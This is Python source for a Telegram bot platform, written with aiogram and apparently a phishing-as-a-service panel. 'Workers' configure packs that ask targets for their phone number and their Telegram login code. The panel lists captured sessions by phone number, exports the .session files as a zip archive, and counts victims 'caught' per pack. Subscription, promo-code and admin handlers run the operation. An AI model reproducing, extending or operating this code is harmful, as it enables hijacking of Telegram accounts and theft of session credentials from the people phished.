@router.message(CustomPack.button)
async def cp_button(m: Message, state: FSMContext):
    await state.update_data(cp_button=m.text.strip()[:60])
    await m.answer(
        "Шаг 4/6 — текст <b>запроса номера</b>\n"
        "(после нажатия кнопки):",
        parse_mode="HTML",
        reply_markup=cancel(),
    )
    await state.set_state(CustomPack.ask_phone)

@router.message(CustomPack.ask_phone)
async def cp_phone(m: Message, state: FSMContext):
    await state.update_data(cp_ask_phone=m.text)
    await m.answer(
        "Шаг 5/6 — текст <b>запроса кода</b> из Telegram:",
        parse_mode="HTML",
        reply_markup=cancel(),
    )
    await state.set_state(CustomPack.ask_code)

@router.message(CustomPack.ask_code)
async def cp_code(m: Message, state: FSMContext):
    await state.update_data(cp_ask_code=m.text)
    await m.answer(
        "Шаг 6/6 — текст <b>успеха</b> после кода\n"
        "(финальное сообщение):",
        parse_mode="HTML",
        reply_markup=cancel(),
    )
    await state.set_state(CustomPack.success)

@router.message(CustomPack.success)
async def cp_success(m: Message, state: FSMContext):
    data = await state.get_data()
    pid = await save_custom_pack(
        m.from_user.id,
        data["cp_name"],
        data["cp_welcome"],
        data["cp_button"],
        data["cp_ask_phone"],
        data["cp_ask_code"],
        m.text,
    )
    await m.answer(
        f"✅ <b>Пак сохранён</b>\n══════════════════\n"
        f"Название · {data['cp_name']}\n"
        f"ID · <code>{pid}</code>\n\n"
        f"Текст /start уже внутри — при создании бота выбери этот пак.",
        parse_mode="HTML",
        reply_markup=main_menu(),
    )
    await state.clear()

@router.callback_query(F.data == "panel")
async def panel(c: CallbackQuery):
    ss = await get_owner_sessions(c.from_user.id, limit=20)
    if not ss:
        await c.message.edit_text("🖥 Сессий нет", reply_markup=back())
        await c.answer()
        return
    from aiogram.utils.keyboard import InlineKeyboardBuilder
    from aiogram.types import InlineKeyboardButton
    b = InlineKeyboardBuilder()
    lines = ["🖥 <b>Панель сессий</b>\n══════════════════"]
    for s in ss[:12]:
        sid, phone, status, created = s
        lines.append(f"• <code>{phone}</code> · {status}")
        b.row(InlineKeyboardButton(text=f"{phone} · {status}", callback_data=f"panel:{sid}"))
    b.row(InlineKeyboardButton(text="« Назад", callback_data="main"))
    await c.message.edit_text("\n".join(lines), parse_mode="HTML", reply_markup=b.as_markup())
    await c.answer()

@router.callback_query(F.data.startswith("panel:"))
async def panel_one(c: CallbackQuery):
    sid = int(c.data.split(":")[1])
    s = await get_session(sid)
    if not s or s[2] != c.from_user.id:
        await c.answer("Нет", show_alert=True)
        return
    await c.message.edit_text(
        f"Сессия <code>{s[3]}</code>\nСтатус · {s[4]}\nID · <code>{sid}</code>",
        parse_mode="HTML",
        reply_markup=session_kb(sid),
    )
    await c.answer()



@router.callback_query(F.data == "ref")
async def ref_link(c: CallbackQuery, bot: Bot):
    me = await bot.get_me()
    link = f"https://t.me/{me.username}?start=ref_{c.from_user.id}"
    u = await get_user(c.from_user.id)
    earned = u[10] if u and len(u) > 10 else 0
    await c.message.edit_text(
        f"🔗 <b>Рефералка</b>\n══════════════════\n"
        f"Твоя ссылка:\n<code>{link}</code>\n\n"
        f"С оплаты реферала — слот тебе + учёт.\n"
        f"Накоплено (условно): {earned}",
        parse_mode="HTML",
        reply_markup=profile_kb(),
    )
    await c.answer()

@router.callback_query(F.data == "export_all")
async def export_all(c: CallbackQuery):
    rows = await get_all_session_paths(c.from_user.id)
    if not rows:
        await c.answer("Нет сессий", show_alert=True)
        return
    import zipfile, os
    from config import ARCHIVES_DIR, SESSIONS_DIR
    from aiogram.types import FSInputFile
    path = str(ARCHIVES_DIR / f"export_{c.from_user.id}.zip")
    n = 0
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as z:
        for sid, phone, sp in rows:
            raw = str(SESSIONS_DIR / f"s_{sid}.session")
            if os.path.exists(raw):
                z.write(raw, arcname=f"{phone}_{sid}.session")
                n += 1
            elif sp and os.path.exists(sp) and sp.endswith(".zip"):
                z.write(sp, arcname=os.path.basename(sp))
                n += 1
    if n == 0:
        await c.answer("Файлы не найдены", show_alert=True)
        return
    await c.message.answer_document(FSInputFile(path), caption=f"📦 Экспорт · {n} файл(ов)")
    await c.answer()

@router.callback_query(F.data == "packstats")
async def packstats(c: CallbackQuery):
    rows = await pack_stats(c.from_user.id)
    if not rows:
        await c.message.edit_text("Статы пока нет", reply_markup=profile_kb())
        await c.answer()
        return
    lines = ["📊 <b>Стата паков</b>\n══════════════════"]
    for pack_id, cnt, caught in rows:
        lines.append(f"• <code>{pack_id}</code> · ботов {cnt} · 🎯{caught or 0}")
    await c.message.edit_text("\n".join(lines), parse_mode="HTML", reply_markup=profile_kb())
    await c.answer()

@router.callback_query(F.data.startswith("botstop:"))
async def bot_stop(c: CallbackQuery):
    bid = int(c.data.split(":")[1])
    await stop_child_bot(bid)
    await c.answer("Остановлен", show_alert=True)

@router.callback_query(F.data.startswith("botstart:"))
async def bot_start(c: CallbackQuery, bot: Bot):
    bid = int(c.data.split(":")[1])
    ok = await restart_child_bot(bid, bot)
    await c.answer("Запущен" if ok else "Ошибка", show_alert=True)

@router.callback_query(F.data.startswith("botdel:"))
async def bot_del(c: CallbackQuery):
    bid = int(c.data.split(":")[1])
    await stop_child_bot(bid)
    await delete_bot(bid, c.from_user.id)
    await c.answer("Удалён", show_alert=True)
    await c.message.edit_text("Бот удалён", reply_markup=back())

@router.callback_query(F.data.startswith("botmgr:"))
async def bot_mgr(c: CallbackQuery):
    bid = int(c.data.split(":")[1])
    await c.message.edit_text(f"Управление ботом <code>{bid}</code>", parse_mode="HTML", reply_markup=bot_manage_kb(bid))
    await c.answer()


@router.callback_query(F.data.startswith("banuser:"))
async def banuser(c: CallbackQuery, bot: Bot):
    if c.from_user.id != ADMIN_ID:
        return
    uid = int(c.data.split(":")[1])
    await set_banned(uid, 1)
    await c.answer("Забанен", show_alert=True)
    await c.message.answer(f"🚫 <code>{uid}</code> забанен", parse_mode="HTML")
    try:
        await bot.send_message(uid, "🚫 Ваш аккаунт заблокирован администратором.")
    except Exception:
        pass
    await notify_admin(bot, f"🚫 Забанен <code>{uid}</code>")

@router.message(Command("admin"))
async def admin_cmd(m: Message):
    if m.from_user.id != ADMIN_ID:
        return
    await m.answer("❖ Админ-панель", reply_markup=admin_kb())

@router.callback_query(F.data == "adm:menu")
async def adm_menu(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return
    await c.message.edit_text("❖ Админ-панель", reply_markup=admin_kb())
    await c.answer()

@router.callback_query(F.data == "adm:st")
async def adm_st(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID: return
    s = await get_stats()
    text = (
        f"📊 <b>Статистика</b>\n══════════════════\n"
        f"Юзеров · {s['users']}\n"
        f"Ботов · {s['bots']}\n"
        f"Сессий · {s['sessions']}\n"
        f"Успешных · {s['success']}"
    )
    await c.message.edit_text(text, parse_mode="HTML", reply_markup=admin_kb())
    await c.answer()

@router.callback_query(F.data == "adm:sub")
async def adm_sub(c: CallbackQuery, state: FSMContext):
    if c.from_user.id != ADMIN_ID: return
    await c.message.edit_text("❖ Отправь Telegram ID пользователя:", reply_markup=back())
    await state.set_state(Adm.sub_id)
    await c.answer()

@router.message(Adm.sub_id)
async def adm_sub_id(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID: return
    try:
        uid = int(m.text.strip())
        await state.update_data(target=uid)
        await m.answer(f"Выбери подписку для <code>{uid}</code>:", parse_mode="HTML",
                       reply_markup=sub_choose_kb(uid))
        await state.clear()
    except:
        await m.answer("Плохой ID")

@router.callback_query(F.data.startswith("givesub:"))
async def givesub(c: CallbackQuery, bot: Bot):
    if c.from_user.id != ADMIN_ID: return
    _, kind, uid = c.data.split(":")
    uid = int(uid)
    now = int(time.time())
    worker_msg = ""
    if kind == "week":
        await update_user(uid, bots_left=SUB_WEEK_BOTS, create_limit=SUB_WEEK_CREATE,
                          sub_type="week", sub_until=now+7*86400, unlimited=0)
        msg = f"⚡ Неделя выдана {uid}"
        worker_msg = "⚡ Вам выдана подписка на 7 дней"
    elif kind == "month":
        await update_user(uid, bots_left=SUB_MONTH_BOTS, create_limit=SUB_MONTH_CREATE,
                          sub_type="month", sub_until=now+30*86400, unlimited=0)
        msg = f"🔥 Месяц выдан {uid}"
        worker_msg = "🔥 Вам выдана подписка на 30 дней"
    elif kind == "day1":
        await update_user(uid, bots_left=SUB_DAY_BOTS, create_limit=SUB_DAY_CREATE,
                          sub_type="1d", sub_until=now+1*86400, unlimited=0)
        msg = f"⏱ 1 день выдан {uid}"
        worker_msg = "⏱ Вам выдана подписка на 1 день"
    elif kind == "day2":
        await update_user(uid, bots_left=SUB_DAY_BOTS, create_limit=SUB_DAY_CREATE,
                          sub_type="2d", sub_until=now+2*86400, unlimited=0)
        msg = f"⏱ 2 дня выданы {uid}"
        worker_msg = "⏱ Вам выдана подписка на 2 дня"
    elif kind == "day3":
        await update_user(uid, bots_left=SUB_DAY_BOTS, create_limit=SUB_DAY_CREATE,
                          sub_type="3d", sub_until=now+3*86400, unlimited=0)
        msg = f"⏱ 3 дня выданы {uid}"
        worker_msg = "⏱ Вам выдана подписка на 3 дня"
    else:
        await update_user(uid, bots_left=SUB_UNLIM_BOTS, create_limit=SUB_UNLIM_CREATE,
                          sub_type="unlimited", unlimited=1)
        msg = f"👑 Безлимит выдан {uid}"
        worker_msg = "👑 Вам выдан безлимит"
    await c.message.edit_text(msg, reply_markup=admin_kb())
    await c.answer()
    if worker_msg:
        try:
            await bot.send_message(uid, worker_msg)
        except Exception:
            pass

@router.callback_query(F.data.startswith("takesub:"))
async def takesub(c: CallbackQuery, bot: Bot):
    if c.from_user.id != ADMIN_ID:
        return
    uid = int(c.data.split(":")[1])
    await update_user(
        uid,
        bots_left=FREE_BOTS,
        create_limit=FREE_CREATE,
        sub_type="free",
        sub_until=0,
        unlimited=0,
    )
    await c.message.edit_text(f"🚫 Подписка забрана у {uid}", reply_markup=admin_kb())
    await c.answer("Забрано")
    try:
        await bot.send_message(uid, "🚫 У вас забрали подписку. Тариф сброшен на free.")
    except Exception:
        pass
    await notify_admin(bot, f"🚫 Админ забрал подписку у <code>{uid}</code>")

@router.callback_query(F.data.startswith("takeslots:"))
async def takeslots_cb(c: CallbackQuery, bot: Bot):
    if c.from_user.id != ADMIN_ID:
        return
    parts = c.data.split(":")
    uid, amount = int(parts[1]), int(parts[2])
    u = await get_user(uid)
    current = u[3] if u else 0
    new_val = max(0, current - amount)
    await update_user(uid, bots_left=new_val)
    await c.answer(f"−{amount} слотов", show_alert=True)
    try:
        await bot.send_message(
            uid,
            f"➖ У вас забрали {amount} слотов. Сейчас: {new_val}",
        )
    except Exception:
        pass
    try:
        await c.message.answer(
            f"➖ У <code>{uid}</code> забрано {amount} слотов (теперь {new_val})",
            parse_mode="HTML",
        )
    except Exception:
        pass

@router.callback_query(F.data == "adm:slots")
async def adm_slots(c: CallbackQuery, state: FSMContext):
    if c.from_user.id != ADMIN_ID: return
    await c.message.edit_text("❖ ID пользователя:", reply_markup=back())
    await state.set_state(Adm.slots_id)
    await c.answer()

@router.message(Adm.slots_id)
async def slots_id(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID: return
    try:
        uid = int(m.text.strip())
        await state.update_data(target=uid)
        await m.answer("Сколько слотов добавить? (число)")
        await state.set_state(Adm.slots_amount)
    except:
        await m.answer("Плохой ID")

@router.message(Adm.slots_amount)
async def slots_amount(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID: return
    try:
        amount = int(m.text.strip())
        data = await state.get_data()
        uid = data["target"]
        u = await get_user(uid)
        current = u[3] if u else 0
        new_val = current + amount
        await update_user(uid, bots_left=new_val)
        await m.answer(f"➕ {uid} теперь слотов: {new_val}", reply_markup=admin_kb())
        try:
            if amount >= 0:
                await m.bot.send_message(uid, f"➕ Вам начислено {amount} слотов. Сейчас: {new_val}")
            else:
                await m.bot.send_message(uid, f"➖ У вас забрали {abs(amount)} слотов. Сейчас: {new_val}")
        except Exception:
            pass
    except:
        await m.answer("Плохое число")
    await state.clear()

@router.callback_query(F.data == "adm:unlim")
async def adm_unlim(c: CallbackQuery, state: FSMContext):
    if c.from_user.id != ADMIN_ID: return
    await c.message.edit_text("❖ ID для безлимита:", reply_markup=back())
    await state.set_state(Adm.unlim_id)
    await c.answer()

@router.message(Adm.unlim_id)
async def unlim_id(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID: return
    try:
        uid = int(m.text.strip())
        await update_user(uid, bots_left=99999, create_limit=99999,
                          sub_type="unlimited", unlimited=1)
        await m.answer(f"👑 Безлимит выдан {uid}", reply_markup=admin_kb())
        try:
            await m.bot.send_message(uid, "👑 Вам выдан безлимит")
        except Exception:
            pass
    except:
        await m.answer("Плохой ID")
    await state.clear()

@router.callback_query(F.data == "adm:info")
async def adm_info(c: CallbackQuery, state: FSMContext):
    if c.from_user.id != ADMIN_ID: return
    await c.message.edit_text("❖ ID пользователя:", reply_markup=back())
    await state.set_state(Adm.info_id)
    await c.answer()

@router.message(Adm.info_id)
async def info_id(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID: return
    try:
        uid = int(m.text.strip())
        u = await get_user(uid)
        if not u:
            await m.answer("Юзер не найден")
        else:
            bots = await count_bots(uid)
            text = (
                f"🔍 <b>Инфо</b>\n══════════════════\n"
                f"ID · <code>{u[0]}</code>\n"
                f"Username · @{u[1] or '—'}\n"
                f"Тариф · {u[5]}\n"
                f"Слотов · {u[3]}\n"
                f"Лимит ботов · {u[4]}\n"
                f"Unlimited · {u[7]}\n"
                f"Поймано · {u[8]}\n"
                f"Ботов сейчас · {bots}"
            )
            await m.answer(text, parse_mode="HTML", reply_markup=admin_kb())
    except:
        await m.answer("Плохой ID")
    await state.clear()

@router.callback_query(F.data == "adm:bc")
async def adm_bc(c: CallbackQuery, state: FSMContext):
    if c.from_user.id != ADMIN_ID: return
    await c.message.edit_text("❖ Текст рассылки:", reply_markup=back())
    await state.set_state(Adm.bc)
    await c.answer()

@router.message(Adm.bc)
async def bc(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID: return
    await state.update_data(text=m.text)
    await m.answer(f"{m.text}\n\nОтправить всем?", reply_markup=yesno("bcgo"))

@router.callback_query(F.data == "bcgo")
async def bcgo(c: CallbackQuery, state: FSMContext, bot: Bot):
    if c.from_user.id != ADMIN_ID: return
    text = (await state.get_data()).get("text", "")
    users = await get_all_users()
    n = 0
    for u in users:
        try:
            await bot.send_message(u[0], text)
            n += 1
            await asyncio.sleep(0.05)
        except: pass
    await c.message.edit_text(f"❖ Доставлено: {n}")
    await state.clear()
    await c.answer()

@router.callback_query(F.data == "noop")
async def noop(c: CallbackQuery):
    await c.answer()


# ─── Промокоды (воркер) ───────────────────────────────────────
@router.callback_query(F.data == "promo")
async def promo_start(c: CallbackQuery, state: FSMContext):
    await c.message.edit_text(
        "🎟 <b>Промокод</b>\n══════════════════\nОтправь код одним сообщением:",
        parse_mode="HTML",
        reply_markup=cancel()
    )
    await state.set_state(PromoUser.wait_code)
    await c.answer()

@router.message(PromoUser.wait_code)
async def promo_apply(m: Message, state: FSMContext):
    code = (m.text or "").strip()
    if not code:
        await m.answer("Пустой код. Попробуй ещё.")
        return
    ok, msg = await use_promo(code, m.from_user.id)
    await state.clear()
    if ok:
        await m.answer(f"✅ {msg}", reply_markup=main_menu())
        uname = f"@{m.from_user.username}" if m.from_user.username else str(m.from_user.id)
        await notify_admin(
            m.bot,
            f"🎟 Промо <code>{code.upper()}</code> активировал {uname} (<code>{m.from_user.id}</code>)\n{msg}",
        )
    else:
        await m.answer(f"❌ {msg}", reply_markup=main_menu())


# ─── Админ: промо ─────────────────────────────────────────────
@router.callback_query(F.data == "adm:promo")
async def adm_promo(c: CallbackQuery, state: FSMContext):
    if c.from_user.id != ADMIN_ID:
        return
    await c.message.edit_text(
        "🎟 <b>Новый промокод</b>\n\nОтправь сам код (латиница/цифры):",
        parse_mode="HTML",
        reply_markup=back()
    )
    await state.set_state(Adm.promo_code)
    await c.answer()

@router.message(Adm.promo_code)
async def adm_promo_code(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID:
        return
    code = (m.text or "").strip().upper()
    if len(code) < 3:
        await m.answer("Слишком короткий")
        return
    await state.update_data(p_code=code)
    await m.answer(
        "Тип промо?\n"
        "• days — N дней (1/2/3…)\n"
        "• week — неделя\n"
        "• month — месяц\n"
        "• unlim — безлимит\n"
        "• slots — +N слотов\n"
        "• create — +N лимит созданий\n\n"
        "Напиши одно слово:"
    )
    await state.set_state(Adm.promo_kind)

@router.message(Adm.promo_kind)
async def adm_promo_kind(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID:
        return
    kind = (m.text or "").strip().lower()
    if kind not in ("days", "day", "week", "month", "unlim", "slots", "create"):
        await m.answer("Нужен: days / week / month / unlim / slots / create")
        return
    if kind == "day":
        kind = "days"
    await state.update_data(p_kind=kind)
    if kind in ("slots", "create", "days"):
        prompt = {
            "slots": "Число (сколько слотов):",
            "create": "Число (лимит созданий):",
            "days": "Сколько дней подписки? (1 / 2 / 3 …):",
        }[kind]
        await m.answer(prompt)
        await state.set_state(Adm.promo_value)
    else:
        await state.update_data(p_value=0)
        await m.answer("Макс. активаций (0 = безлимит):")
        await state.set_state(Adm.promo_uses)

@router.message(Adm.promo_value)
async def adm_promo_value(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID:
        return
    try:
        val = int(m.text.strip())
    except Exception:
        await m.answer("Число")
        return
    await state.update_data(p_value=val)
    await m.answer("Макс. активаций (0 = безлимит):")
    await state.set_state(Adm.promo_uses)

@router.message(Adm.promo_uses)
async def adm_promo_uses(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID:
        return
    try:
        uses = int(m.text.strip())
    except Exception:
        await m.answer("Число")
        return
    await state.update_data(p_uses=uses)
    await m.answer("Срок в днях (0 = без срока):")
    await state.set_state(Adm.promo_days)

@router.message(Adm.promo_days)
async def adm_promo_days(m: Message, state: FSMContext):
    if m.from_user.id != ADMIN_ID:
        return
    try:
        days = int(m.text.strip())
    except Exception:
        await m.answer("Число")
        return
    data = await state.get_data()
    code = data["p_code"]
    kind = data["p_kind"]
    value = int(data.get("p_value") or 0)
    uses = int(data.get("p_uses") or 0)
    expires = int(time.time()) + days * 86400 if days > 0 else 0
    await create_promo(code, kind, value, uses, expires, m.from_user.id)
    await state.clear()
    exp_txt = f"{days}д" if days else "∞"
    await m.answer(
        f"✅ Промо <code>{code}</code>\n"
        f"Тип · {kind}\nЗначение · {value}\nАктиваций · {uses or '∞'}\nСрок · {exp_txt}",
        parse_mode="HTML",
        reply_markup=admin_kb()
    )

@router.callback_query(F.data == "adm:promolist")
async def adm_promolist(c: CallbackQuery):
    if c.from_user.id != ADMIN_ID:
        return
    rows = await list_promos(25)
    if not rows:
        await c.message.edit_text("Промокодов нет", reply_markup=admin_kb())
        await c.answer()
        return
    lines = ["📋 <b>Промокоды</b>\n══════════════════"]
    for code, kind, value, max_uses, used, expires in rows:
        left = "∞" if max_uses == 0 else f"{max_uses - used}"
        lines.append(f"<code>{code}</code> · {kind} · val={value} · ост.{left}")
    await c.message.edit_text("\n".join(lines), parse_mode="HTML", reply_markup=admin_kb())
    await c.answer()

@router.callback_query(F.data == "adm:restartall")
async def adm_restartall(c: CallbackQuery, bot: Bot):
    if c.from_user.id != ADMIN_ID:
        return
    n = await restart_all(bot)
    await c.message.edit_text(f"♻️ Рестарт: {n} ботов · live {running_count()}", reply_markup=admin_kb())
    await c.answer()
